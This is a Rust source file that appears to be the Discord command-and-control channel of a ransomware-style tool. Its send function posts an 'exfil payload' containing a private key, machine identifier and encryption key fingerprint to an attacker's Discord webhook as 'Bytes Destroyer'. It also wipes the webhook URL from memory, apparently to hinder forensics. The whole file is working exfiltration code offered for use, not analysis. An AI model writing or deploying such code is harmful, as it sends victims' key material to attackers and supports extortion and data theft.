// src/c2/discord.rs
use std::time::Duration;

use serde_json::json;
use zeroize::Zeroize;

use crate::c2::c2_manager::{Channel, ChannelError, ExfilPayload};

const TIMEOUT: Duration = Duration::from_secs(10);

fn print_err(e: ChannelError) {
    let s = match e {
        ChannelError::Connection => "connection error",
        ChannelError::Timeout => "request timed out",
        ChannelError::RateLimited => "rate limited",
        ChannelError::InvalidConfig => "invalid webhook",
        ChannelError::Other => "unexpected error",
    };
    eprintln!("[discord] {}", s);
}

/// Map a ureq v3 transport error to ChannelError.
/// Status codes are handled by the caller (see `classify_status`), not here.
fn map_ureq_error(e: ureq::Error) -> ChannelError {
    match e {
        ureq::Error::Timeout(_) => ChannelError::Timeout,
        ureq::Error::ConnectionFailed => ChannelError::Connection,
        ureq::Error::Io(io_err) => match io_err.kind() {
            std::io::ErrorKind::ConnectionRefused
            | std::io::ErrorKind::ConnectionReset
            | std::io::ErrorKind::ConnectionAborted => ChannelError::Connection,
            std::io::ErrorKind::TimedOut => ChannelError::Timeout,
            _ => ChannelError::Other,
        },
        // Any remaining variant (StatusCode, Rustls, BadUri, ...) is
        // classified as Other. StatusCode should not reach here because
        // the agent is configured with `http_status_as_error(false)`.
        _ => ChannelError::Other,
    }
}

/// Classify an HTTP status code. Used after `http_status_as_error(false)`
/// makes non-2xx responses arrive as `Ok(Response)`.
fn classify_status(code: u16) -> ChannelError {
    match code {
        401 | 404 => ChannelError::InvalidConfig,
        429 => ChannelError::RateLimited,
        _ => ChannelError::Other,
    }
}

fn build_agent() -> ureq::Agent {
    ureq::Agent::config_builder()
        .timeout_global(Some(TIMEOUT))
        .http_status_as_error(false)
        .build()
        .new_agent()
}

pub struct DiscordWebhook {
    pub url: String,
}

impl Drop for DiscordWebhook {
    fn drop(&mut self) {
        self.url.zeroize();
    }
}

impl DiscordWebhook {
    pub fn new(url: String) -> Result<Self, ChannelError> {
        if !url.starts_with("https://discord.com/api/webhooks/")
            && !url.starts_with("https://discordapp.com/api/webhooks/")
        {
            return Err(ChannelError::InvalidConfig);
        }
        Ok(DiscordWebhook { url })
    }

    /// Probe the webhook. Discord rejects empty content (50006), so the
    /// probe sends an embed-only body with no `content` field — this is
    /// valid and produces a visible (but empty) embed in the channel.
    /// If you want a zero-side-effect probe, drop this method entirely
    /// and let `send()` discover a dead webhook.
    pub fn validate(&self) -> Result<(), ChannelError> {
        let probe = json!({
            "embeds": [{
                "title": "Surprise",
                "color": 0x3D2022
            }]
        });

        let agent = build_agent();
        let resp = agent
            .post(&self.url)
            .query("wait", "true")
            .send_json(&probe)
            .map_err(map_ureq_error)?;

        let status = resp.status().as_u16();
        if (200..300).contains(&status) {
            Ok(())
        } else {
            Err(classify_status(status))
        }
    }

    pub fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let body = json!({
            "username": "Bytes Destroyer",
            "content": "@everyone",
            "allowed_mentions": { "parse": ["everyone"] },
            "embeds": [{
                "title": "Machine Information",
                "color": 0x3D2022,
                "fields": [
                    { "name": "Private Key", "value": &p.private_key, "inline": false },
                    { "name": "Machine Identifier", "value": &p.machine_identifier, "inline": false },
                    { "name": "Encryption Key Fingerprint", "value": &p.encryption_key_fingerprint, "inline": false }
                ]
            }]
        });

        let agent = build_agent();
        let resp = agent
            .post(&self.url)
            .query("wait", "true")
            .send_json(&body)
            .map_err(map_ureq_error)?;

        let status = resp.status().as_u16();
        if (200..300).contains(&status) {
            Ok(())
        } else {
            Err(classify_status(status))
        }
    }
}

pub struct DiscordChannel {
    pub url: String,
}

impl Channel for DiscordChannel {
    fn name(&self) -> &'static str {
        "discord"
    }

    fn validate(&self) -> Result<(), ChannelError> {
        if !self.url.starts_with("https://discord.com/api/webhooks/")
            && !self.url.starts_with("https://discordapp.com/api/webhooks/")
        {
            return Err(ChannelError::InvalidConfig);
        }

        DiscordWebhook::new(self.url.clone())?
            .validate()
            .map_err(|e| { print_err(e); e })
    }

    fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let webhook = DiscordWebhook::new(self.url.clone())
            .map_err(|e| { print_err(e); e })?;
        webhook.send(p).map_err(|e| { print_err(e); e })
    }

    fn destroy(&mut self) {
        self.url.zeroize();
    }
}